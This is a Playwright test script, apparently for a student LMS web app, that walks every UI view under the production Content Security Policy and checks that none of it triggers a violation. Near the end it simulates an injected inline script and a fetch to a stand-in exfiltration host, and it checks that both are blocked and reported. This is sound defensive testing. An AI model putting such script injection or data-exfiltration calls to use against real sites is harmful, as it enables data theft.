// DP04.24: option C under the production security headers, over the gateway's real web-serving path (not in CI:
// needs Playwright + Chromium). Run after the web build:
//   node apps/web/build.mjs && node --import tsx tests/web-security-chromium.mjs [outDir]
//
// The document comes from withStudentWeb (workers/gateway/src/web-serving.ts), so the browser enforces exactly the
// headers it sends. Behind it, a synthetic gateway answers with check-scenarios.mjs's "full" live state (verified
// account, collected round, inbox, calendar, study draft, lecture), plus recording availability and a study deck.
// At 1440 and 390 the page walks every option C view, the command palette, the connections dialog, the onboarding
// stage, a live microphone recording start (Chromium's fake device), the sandboxed slide preview, and a switch to options
// a, b and d (each runs from its inert payload on first choice) and back.
// Every securitypolicyviolation event and every CSP console report is counted, and the walk must produce none.
// Then two attacks must be blocked and reported: an inserted inline script (it must not run) and a fetch to another
// origin (it must never reach the network). Without the policy both attacks succeed, so this script fails.
import assert from "node:assert/strict";
import { mkdir, readFile } from "node:fs/promises";
import { createRequire } from "node:module";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { SCENARIOS } from "../apps/web/scripts/check-scenarios.mjs";
import { withStudentWeb } from "../workers/gateway/src/web-serving.ts";

const { chromium } = createRequire(import.meta.url)("playwright");
const out = process.argv[2] ?? join(tmpdir(), "dp04-24-security");
await mkdir(out, { recursive: true });
const html = await readFile(new URL("../apps/web/dist/index.html", import.meta.url), "utf8");
const origin = "https://fixture.invalid", full = SCENARIOS.full;
const DECK = { profile: { id: "synthetic", revision: "1" }, template: "minimal-report", templateRevision: "1", mode: "paper",
  sources: [{ key: "s1", title: "합성 강의 노트", artifactId: "test-notes/1", revisionId: "1", locator: "p. 3" }],
  slides: [{ id: "cover", type: "cover", kicker: "복습", title: "합성 슬라이드 1", subtitle: "테스트", meta: "" },
    { id: "c1", type: "content", kicker: "단원", title: "합성 슬라이드 2", bullets: [{ text: "실습 장소 확인", sources: ["s1"] }] }] };
const DECK_HTML = "<!doctype html><html><head><title>deck</title></head><body>"
  + "<section class=\"slide\"><h1>합성 슬라이드 1</h1></section><section class=\"slide\"><h1>합성 슬라이드 2</h1></section></body></html>";

/** The synthetic gateway behind the real document path: every answer is clearly-test data, nothing leaves the machine. */
function syntheticGateway() {
  const own = full.make();
  return { async fetch(request) {
    const url = new URL(request.url);
    let body = null; try { body = await request.json(); } catch { /* not JSON */ }
    if (url.pathname === "/api/student/recordings/status") return Response.json({ available: true, tenantId: "app:test" });
    if (url.pathname === "/api/student/study-deck") return Response.json({ status: "ok", draft: body?.draft, deck: DECK, html: DECK_HTML });
    const [status, json] = own.api(request.method, url.pathname, body, url.searchParams)
      ?? (url.pathname === "/api/student/connection" && request.method === "GET" ? full.connection
        : url.pathname === "/api/student/overview" && request.method === "GET" ? full.overview : full.other);
    return Response.json(json, { status });
  } };
}

const browser = await chromium.launch({ headless: true, executablePath: process.env.LMS_CHROMIUM_BIN,
  args: ["--disable-background-networking", "--use-fake-device-for-media-stream", "--use-fake-ui-for-media-stream"] });
let failed = 0;
const check = (label, ok, detail = "") => { console.log(`${ok ? " ok " : "FAIL"} ${label}${ok || !detail ? "" : "  — " + detail}`); if (!ok) failed++; };
try {
  for (const width of [1440, 390]) {
    const app = withStudentWeb(syntheticGateway(), () => html);
    const context = await browser.newContext({ viewport: { width, height: width < 500 ? 844 : 900 }, permissions: ["microphone"] });
    const offOrigin = [], reports = [], errors = [];
    await context.route("**/*", async route => {
      const request = route.request(), url = new URL(request.url());
      if (url.origin !== origin) { offOrigin.push(url.origin); return route.abort(); }
      const response = await app.fetch(new Request(url, { method: request.method(), headers: await request.allHeaders(),
        body: request.postDataBuffer() ?? undefined }));
      await route.fulfill({ status: response.status, headers: Object.fromEntries(response.headers), body: Buffer.from(await response.arrayBuffer()) });
    });
    // Recorded in every frame before any app script runs; the console catches reports from frames it cannot enter.
    await context.addInitScript(() => {
      window.__csp = [];
      document.addEventListener("securitypolicyviolation", e => window.__csp.push(
        { directive: e.effectiveDirective, blocked: e.blockedURI, sample: e.sample, at: e.sourceFile + ":" + e.lineNumber }));
    });
    const page = await context.newPage(); page.setDefaultTimeout(10_000);
    await page.clock.setFixedTime(new Date("2026-09-15T01:17:00Z"));
    page.on("console", m => { if (/Content.Security.Policy|Refused to/i.test(m.text())) reports.push(m.text().slice(0, 240)); });
    page.on("pageerror", e => errors.push(e.message.slice(0, 200)));
    const violations = () => page.evaluate(() => window.__csp.slice());
    const shot = name => page.screenshot({ path: join(out, `c-${width}-${name}.png`) });
    const settle = () => page.waitForTimeout(400);
    // DP04.54: an overlay closed from its own UI pops its history entry (core/back.ts, DP04.17). That Back step lands
    // asynchronously, and a navigation started before it lands is cancelled by it (net::ERR_ABORTED). So a close that
    // is followed by a navigation waits for that step: the popstate the product promises, not a timer.
    const closesWithBack = async close => {
      await page.evaluate(() => { window.__backLanded = false; addEventListener("popstate", () => { window.__backLanded = true; }, { once: true }); });
      await close();
      await page.waitForFunction(() => window.__backLanded === true);
    };

    // the onboarding stage on a first visit (a verified live student never sees it, rule K2, so the preview shows it
    // under the same document and headers), then leave it and continue live
    await page.goto(origin + "/?mode=preview&ui=c");
    await page.locator("#lms-onboarding:not([hidden])").waitFor();
    await shot("onboarding");
    await page.locator("#lms-onboarding [data-command='skip']").first().click();
    await page.waitForFunction(() => !document.documentElement.dataset.lmsOnb);
    // the connections dialog, through the option's own on-screen entry (or the control that reveals it), as check.mjs does
    const pick = selector => page.evaluate(sel => {
      document.querySelectorAll("[data-check-hit]").forEach(e => e.removeAttribute("data-check-hit"));
      const hit = [...document.querySelectorAll(sel)].find(e => { const r = e.getBoundingClientRect(), cs = getComputedStyle(e);
        return r.width > 0 && r.height > 0 && r.right > 0 && r.left < innerWidth && cs.visibility !== "hidden" && Number(cs.opacity) > 0
          && !e.closest("[hidden], [inert], [aria-hidden='true']"); });
      hit?.setAttribute("data-check-hit", ""); return !!hit;
    }, selector);
    if (!await pick("[data-lms-connections]") && await pick("[data-lms-connections-via]")) {
      await page.click("[data-check-hit]"); await page.waitForTimeout(700); await pick("[data-lms-connections]");
    }
    await page.click("[data-check-hit]");
    await page.locator("#lms-connections-dialog[open]").waitFor(); await shot("dialog");
    await closesWithBack(() => page.keyboard.press("Escape"));
    await page.goto(origin + "/?ui=c&onboarding=0");
    await page.waitForFunction(() => (document.querySelector("#app")?.childElementCount ?? 0) > 0); await settle();
    // every option C view
    for (const view of ["today", "board", "notes", "calendar", "courses", "settings"]) {
      await page.evaluate(v => { location.hash = "#" + v; }, view); await settle(); await shot(view);
    }
    // the command palette and the connections dialog
    await page.evaluate(() => { location.hash = "#today"; }); await settle();
    await page.keyboard.press("Control+k"); await page.locator("#c-cmdk:not([hidden])").waitFor(); await shot("palette");
    await closesWithBack(() => page.keyboard.press("Escape"));
    // a live recording start (fake microphone), then stop
    await page.evaluate(() => { location.hash = "#settings"; }); await settle();
    const recording = page.locator("[data-live-recording]");
    const closed = page.locator('[aria-label="녹음 및 전사"]').locator("xpath=ancestor::details[not(@open)]/summary");
    while (await closed.count()) await closed.first().click();
    await recording.getByRole("button", { name: "마이크 녹음 준비", exact: true }).click();
    await recording.getByRole("checkbox", { name: "녹음 구간을 내 계정에 저장" }).check();
    await recording.getByRole("button", { name: /^(녹음 시작|새로 녹음)$/ }).click();
    await recording.locator("[data-live-status]", { hasText: "녹음 중이에요." }).waitFor();
    await shot("recording"); await page.waitForTimeout(1200);
    await recording.getByRole("button", { name: "녹음 마치기", exact: true }).click(); await settle();
    // the sandboxed slide preview from the study draft
    await page.evaluate(() => { location.hash = "#notes"; }); await settle();
    await page.getByRole("button", { name: "슬라이드 만들기" }).first().click();
    const frame = page.locator(".c-sl-frame iframe");
    await frame.waitFor();
    await page.frameLocator(".c-sl-frame iframe").getByText("합성 슬라이드 1").waitFor();
    await shot("slides");
    // an option switch and back
    const choose = async option => {
      const toggle = page.locator(".lms-switcher__toggle");
      if (await toggle.getAttribute("aria-expanded") !== "true") await toggle.click();
      await page.locator(`.lms-switcher__opt[data-option='${option}']`).click(); await settle();
      await page.waitForFunction(o => document.documentElement.dataset.option === o, option);
    };
    // options a, b and d ship as inert payloads that run on first choice (DP04.18 2a): each must run under the policy
    for (const option of ["a", "b", "d"]) {
      await choose(option); await shot("option-" + option);
      check(`${width}: option ${option} ran from its payload`, await page.evaluate(o => !!document.querySelector(`script[data-lms-option-loaded="${o}"]`), option));
    }
    await choose("c");

    const walked = await violations();
    check(`${width}: the whole walk raised no securitypolicyviolation`, walked.length === 0, JSON.stringify(walked.slice(0, 3)));
    check(`${width}: no CSP report in the console`, reports.length === 0, reports.slice(0, 3).join(" | "));
    check(`${width}: no page error`, errors.length === 0, errors.slice(0, 3).join(" | "));

    // attack 1: an inserted inline script must not run and must be reported
    const ran = await page.evaluate(() => { const s = document.createElement("script"); s.textContent = "window.__injected = true;";
      document.body.append(s); return window.__injected === true; });
    await page.waitForTimeout(100);
    const scriptReport = (await violations()).filter(v => /^script-src/.test(v.directive));
    check(`${width}: an injected inline script is blocked`, ran === false);
    check(`${width}: and reported (securitypolicyviolation ${scriptReport[0]?.directive ?? "none"})`, scriptReport.length === 1);
    // attack 2: a fetch to another origin must fail before the network and be reported
    const before = offOrigin.length;
    const fetched = await page.evaluate(() => fetch("https://exfiltrate.example/collect?k=1").then(() => "sent", () => "blocked"));
    await page.waitForTimeout(100);
    const connectReport = (await violations()).filter(v => v.directive === "connect-src");
    check(`${width}: a cross-origin fetch is blocked`, fetched === "blocked" && offOrigin.length === before,
      `${fetched}; requests that reached the network layer: ${offOrigin.slice(before).join(",")}`);
    check(`${width}: and reported (${connectReport[0]?.blocked ?? "none"})`, connectReport.length === 1 && /exfiltrate\.example/.test(connectReport[0].blocked));
    await context.close();
  }
} finally { await browser.close(); }
console.log(failed ? `\n${failed} check(s) failed · screenshots ${out}` : `\nall checks passed · screenshots ${out}`);
process.exit(failed ? 1 : 0);
